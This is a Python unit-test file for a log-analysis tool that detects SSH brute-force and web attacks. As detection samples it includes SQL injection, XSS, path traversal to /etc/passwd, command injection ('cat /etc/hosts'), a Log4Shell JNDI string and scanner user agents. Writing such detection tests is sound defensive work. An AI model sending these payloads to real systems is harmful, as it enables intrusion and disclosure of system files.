import gzip
import io
import json
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from datetime import datetime, timedelta, timezone
from pathlib import Path

from logsentinel.cli import main
from logsentinel.detectors import Config, risk_score, run_all
from logsentinel.parsers import parse_access_line, parse_lines, parse_ssh_line, read_log
from logsentinel.report import render_html
from logsentinel.sample import write_samples

T0 = datetime(2026, 3, 1, 10, 0, 0, tzinfo=timezone.utc)


def ssh(t, msg):
    return f"{t:%b} {t.day:>2} {t:%H:%M:%S} srv sshd[123]: {msg}"


def web(t, ip, path, status=200, ua="Mozilla/5.0"):
    return f'{ip} - - [{t:%d/%b/%Y:%H:%M:%S %z}] "GET {path} HTTP/1.1" {status} 512 "-" "{ua}"'


def rules(alerts):
    return {a.rule for a in alerts}


class ParserTests(unittest.TestCase):
    def test_bsd_syslog_line(self):
        ev = parse_ssh_line("Mar  1 10:00:00 srv sshd[42]: Failed password for invalid user bob "
                            "from 192.0.2.9 port 4242 ssh2", 2026)
        self.assertEqual((ev.kind, ev.user, ev.ip), ("failed", "bob", "192.0.2.9"))
        self.assertEqual(ev.timestamp, T0)

    def test_rfc3339_syslog_line(self):
        ev = parse_ssh_line("2026-03-01T10:00:00.123+00:00 srv sshd[1]: Accepted publickey for "
                            "deploy from 2001:db8::1 port 22 ssh2", 2000)
        self.assertEqual((ev.kind, ev.user, ev.ip), ("accepted", "deploy", "2001:db8::1"))
        self.assertEqual(ev.timestamp.year, 2026)

    def test_access_line(self):
        ev = parse_access_line(web(T0, "198.51.100.7", "/a%2520b?x=1", 404, "curl/8"))
        self.assertEqual((ev.ip, ev.method, ev.status, ev.user_agent), ("198.51.100.7", "GET", 404, "curl/8"))
        self.assertEqual(ev.decoded_path, "/a b?x=1")  # double-decoded

    def test_garbage_is_ignored(self):
        events = list(parse_lines(["", "hello world", "kernel: something"], year=2026))
        self.assertEqual(events, [])

    def test_gzip_logs(self):
        with tempfile.TemporaryDirectory() as tmp:
            p = Path(tmp) / "access.log.1.gz"
            with gzip.open(p, "wt", encoding="utf-8") as fh:
                fh.write(web(T0, "198.51.100.7", "/") + "\n")
            self.assertEqual(len(list(read_log(p))), 1)


class SSHDetectorTests(unittest.TestCase):
    def events(self, lines):
        return list(parse_lines(lines, year=2026))

    def test_brute_force_then_success_is_critical(self):
        lines = [ssh(T0 + timedelta(seconds=i * 5), "Failed password for root from 203.0.113.5 port 1 ssh2")
                 for i in range(15)]
        lines.append(ssh(T0 + timedelta(seconds=90), "Accepted password for root from 203.0.113.5 port 1 ssh2"))
        alerts = run_all(self.events(lines))
        self.assertEqual(alerts[0].rule, "ssh-compromise")
        self.assertEqual(alerts[0].severity, "critical")
        self.assertIn("ssh-brute-force", rules(alerts))

    def test_slow_attempts_outside_window_do_not_trigger(self):
        lines = [ssh(T0 + timedelta(minutes=i * 10), "Failed password for root from 203.0.113.5 port 1 ssh2")
                 for i in range(15)]
        self.assertNotIn("ssh-brute-force", rules(run_all(self.events(lines))))

    def test_typo_then_login_is_not_an_attack(self):
        lines = [ssh(T0, "Failed password for alice from 198.51.100.2 port 1 ssh2"),
                 ssh(T0 + timedelta(seconds=5), "Accepted password for alice from 198.51.100.2 port 1 ssh2")]
        self.assertEqual(run_all(self.events(lines)), [])

    def test_password_spraying(self):
        lines = [ssh(T0 + timedelta(seconds=i), f"Invalid user u{i} from 192.0.2.8 port 1") for i in range(6)]
        self.assertIn("ssh-user-enumeration", rules(run_all(self.events(lines))))

    def test_thresholds_are_configurable(self):
        lines = [ssh(T0 + timedelta(seconds=i), "Failed password for root from 203.0.113.5 port 1 ssh2")
                 for i in range(4)]
        self.assertEqual(run_all(self.events(lines)), [])
        alerts = run_all(self.events(lines), Config(brute_force_threshold=3))
        self.assertIn("ssh-brute-force", rules(alerts))


class WebDetectorTests(unittest.TestCase):
    def detect(self, *paths, status=403, ua="Mozilla/5.0"):
        lines = [web(T0 + timedelta(seconds=i), "203.0.113.1", p, status, ua) for i, p in enumerate(paths)]
        return run_all(list(parse_lines(lines)))

    def test_signatures(self):
        cases = {
            "web-sqli": "/item?id=1%27%20OR%20%271%27=%271",
            "web-xss": "/s?q=%3Cscript%3Ealert(1)%3C/script%3E",
            "web-path-traversal": "/dl?f=..%2F..%2Fetc%2Fpasswd",
            "web-command-injection": "/ping?h=1;cat%20/etc/hosts",
            "web-sensitive-files": "/.env",
        }
        for rule, path in cases.items():
            with self.subTest(rule=rule):
                self.assertIn(rule, rules(self.detect(path)))

    def test_double_encoding_is_decoded(self):
        self.assertIn("web-path-traversal", rules(self.detect("/dl?f=%252e%252e%252fetc%252fpasswd")))

    def test_log4shell_in_user_agent(self):
        self.assertIn("web-log4shell", rules(self.detect("/", ua="${jndi:ldap://x/a}")))

    def test_successful_attack_escalates_severity(self):
        blocked = self.detect("/dl?f=../../etc/passwd", status=403)
        served = self.detect("/dl?f=../../etc/passwd", status=200)
        self.assertEqual(blocked[0].severity, "high")
        self.assertEqual(served[0].severity, "critical")

    def test_benign_requests_have_no_alerts(self):
        self.assertEqual(self.detect("/", "/products?id=42", "/search?q=best+laptop+2026",
                                     "/blog/how-to-select-a-from-scratch-recipe", status=200), [])

    def test_scanner_user_agent(self):
        self.assertIn("web-scanner-ua", rules(self.detect("/", ua="Nikto/2.5.0")))

    def test_directory_bruteforce_and_flood(self):
        lines = [web(T0 + timedelta(milliseconds=i * 100), "192.0.2.3", f"/x{i}", 404) for i in range(400)]
        r = rules(run_all(list(parse_lines(lines))))
        self.assertIn("web-dir-bruteforce", r)
        self.assertIn("web-request-flood", r)


class ReportTests(unittest.TestCase):
    def test_html_escapes_attacker_content(self):
        lines = [web(T0, "203.0.113.1", "/s?q=<script>alert('pwn')</script>", 200)]
        events = list(parse_lines(lines))
        out = render_html(events, run_all(events))
        self.assertNotIn("<script>alert('pwn')", out)
        self.assertIn("&lt;script&gt;", out)

    def test_risk_score_is_capped(self):
        lines = [web(T0 + timedelta(seconds=i), "203.0.113.1", p, 200)
                 for i, p in enumerate(["/a?x=../../etc/passwd", "/a?x=;cat%20/etc/passwd",
                                        "/a?x=<script>", "/a?x=1%20union%20select%201"])]
        alerts = run_all(list(parse_lines(lines)))
        self.assertEqual(risk_score(alerts)["203.0.113.1"], 100)


class EndToEndTests(unittest.TestCase):
    def test_demo_dataset(self):
        with tempfile.TemporaryDirectory() as tmp:
            files = write_samples(Path(tmp))
            report = Path(tmp) / "report.json"
            with redirect_stdout(io.StringIO()), redirect_stderr(io.StringIO()):
                code = main(["analyze", *map(str, files), "-f", "json", "-o", str(report)])
            self.assertEqual(code, 1)
            data = json.loads(report.read_text(encoding="utf-8"))
            found = {a["rule"] for a in data["alerts"]}
            for rule in ["ssh-compromise", "ssh-brute-force", "ssh-user-enumeration", "web-sqli",
                         "web-path-traversal", "web-command-injection", "web-xss", "web-log4shell",
                         "web-sensitive-files", "web-scanner-ua", "web-dir-bruteforce", "web-request-flood",
                         "win-compromise", "win-brute-force", "win-user-enumeration"]:
                self.assertIn(rule, found)
            # No legitimate user (198.51.100.0/24) should ever be flagged.
            self.assertFalse([a for a in data["alerts"] if a["ip"].startswith("198.51.100.")])

    def test_fail_on_threshold(self):
        with tempfile.TemporaryDirectory() as tmp:
            log = Path(tmp) / "a.log"
            log.write_text(web(T0, "203.0.113.1", "/", 200, "Nikto/2.5.0") + "\n", encoding="utf-8")
            with redirect_stdout(io.StringIO()):
                self.assertEqual(main(["analyze", str(log)]), 1)
                self.assertEqual(main(["analyze", str(log), "--fail-on", "high"]), 0)


if __name__ == "__main__":
    unittest.main()
